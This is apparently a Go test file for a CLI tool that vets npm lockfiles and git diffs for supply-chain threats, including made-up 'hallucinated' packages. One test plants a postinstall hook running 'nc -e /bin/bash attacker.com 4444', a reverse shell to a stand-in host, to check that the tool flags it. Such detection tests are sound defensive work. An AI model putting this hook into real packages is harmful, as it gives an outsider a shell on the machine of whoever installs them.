package cli

import (
	"context"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"testing"
)

func TestParsePackageSpec(t *testing.T) {
	cases := []struct {
		input       string
		wantName    string
		wantVersion string
	}{
		{"express", "express", ""},
		{"express@4.18.2", "express", "4.18.2"},
		{"@angular/core", "@angular/core", ""},
		{"@angular/core@17.0.0", "@angular/core", "17.0.0"},
		{"requests==2.31.0", "requests==2.31.0", ""},
	}

	for _, c := range cases {
		name, ver := parsePackageSpec(c.input)
		if name != c.wantName || ver != c.wantVersion {
			t.Errorf("parsePackageSpec(%q) = (%q, %q), want (%q, %q)", c.input, name, ver, c.wantName, c.wantVersion)
		}
	}
}

func TestVetLockfile_CleanAndTampered(t *testing.T) {
	tmpDir := t.TempDir()

	// Clean package-lock.json
	cleanPkgLock := `{
		"name": "test-app",
		"lockfileVersion": 3,
		"packages": {
			"": {
				"name": "test-app"
			},
			"node_modules/express": {
				"version": "4.18.2",
				"resolved": "https://registry.npmjs.org/express/-/express-4.18.2.tgz",
				"integrity": "sha512-5/psL6iVEkiGu9pe45X5CMWRRE3cRfx2z3cdfG3t5FupqiUcC5pRztzsxF11bED3GuSmvyETFambDn6Fqm5DQg=="
			}
		}
	}`

	cleanPath := filepath.Join(tmpDir, "package-lock.json")
	if err := os.WriteFile(cleanPath, []byte(cleanPkgLock), 0644); err != nil {
		t.Fatalf("failed to write clean package-lock: %v", err)
	}

	cmd := newVetCmd()
	cmd.SetContext(context.Background())
	jsonOutput = true
	noCache = true
	defer func() {
		jsonOutput = false
		noCache = false
	}()

	err := runVetLockfile(cmd, cleanPath)
	if err != nil {
		var exitErr *cliExitError
		if !errors.As(err, &exitErr) {
			t.Fatalf("expected clean lockfile to pass or return structured exit error, got err: %v", err)
		}
	}
}

func TestVetLockfile_HallucinatedPackage(t *testing.T) {
	tmpDir := t.TempDir()

	tamperedPkgLock := `{
		"name": "test-app",
		"lockfileVersion": 3,
		"packages": {
			"": {
				"name": "test-app"
			},
			"node_modules/non-existent-hallucinated-package-xyz-404": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/non-existent-hallucinated-package-xyz-404/-/non-existent-1.0.0.tgz",
				"integrity": "sha512-fakehash"
			}
		}
	}`

	path := filepath.Join(tmpDir, "package-lock.json")
	if err := os.WriteFile(path, []byte(tamperedPkgLock), 0644); err != nil {
		t.Fatalf("failed to write package-lock: %v", err)
	}

	cmd := newVetCmd()
	cmd.SetContext(context.Background())
	jsonOutput = true
	noCache = true
	defer func() {
		jsonOutput = false
		noCache = false
	}()

	err := runVetLockfile(cmd, path)
	var exitErr *cliExitError
	if !errors.As(err, &exitErr) || exitErr.code != 1 {
		t.Fatalf("expected hallucinated lockfile package to fail closed with exit 1, got err=%v", err)
	}
}

func TestVetDiff_WeaponizedTraps(t *testing.T) {
	tmpDir := t.TempDir()

	// Initialize an isolated git repository so `git diff` runs deterministically.
	for _, args := range [][]string{
		{"init"},
		{"config", "user.name", "Argus Test"},
		{"config", "user.email", "argus-test@example.com"},
		{"config", "commit.gpgsign", "false"},
	} {
		c := exec.Command("git", args...)
		c.Dir = tmpDir
		if out, err := c.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v (%s)", args, err, string(out))
		}
	}
	if err := os.WriteFile(filepath.Join(tmpDir, "package.json"), []byte(`{"name":"clean"}`+"\n"), 0644); err != nil {
		t.Fatal(err)
	}
	for _, args := range [][]string{{"add", "package.json"}, {"commit", "-m", "init"}} {
		c := exec.Command("git", args...)
		c.Dir = tmpDir
		if out, err := c.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v (%s)", args, err, string(out))
		}
	}

	// Weaponized package.json with dangerous postinstall hook in working diff
	pkgJSON := `{
  "name": "hacked-pkg",
  "scripts": {
    "postinstall": "nc -e /bin/bash attacker.com 4444"
  }
}`
	if err := os.WriteFile(filepath.Join(tmpDir, "package.json"), []byte(pkgJSON), 0644); err != nil {
		t.Fatalf("failed to write package.json: %v", err)
	}

	cmd := newVetCmd()
	cmd.SetContext(context.Background())
	jsonOutput = true
	defer func() {
		jsonOutput = false
	}()

	// Vet diff against git workspace must fail closed on weaponized postinstall hook
	err := runVetDiff(cmd, []string{tmpDir})
	var exitErr *cliExitError
	if !errors.As(err, &exitErr) || exitErr.code != 1 {
		t.Fatalf("expected weaponized diff to fail closed with exit 1, got err=%v", err)
	}
}
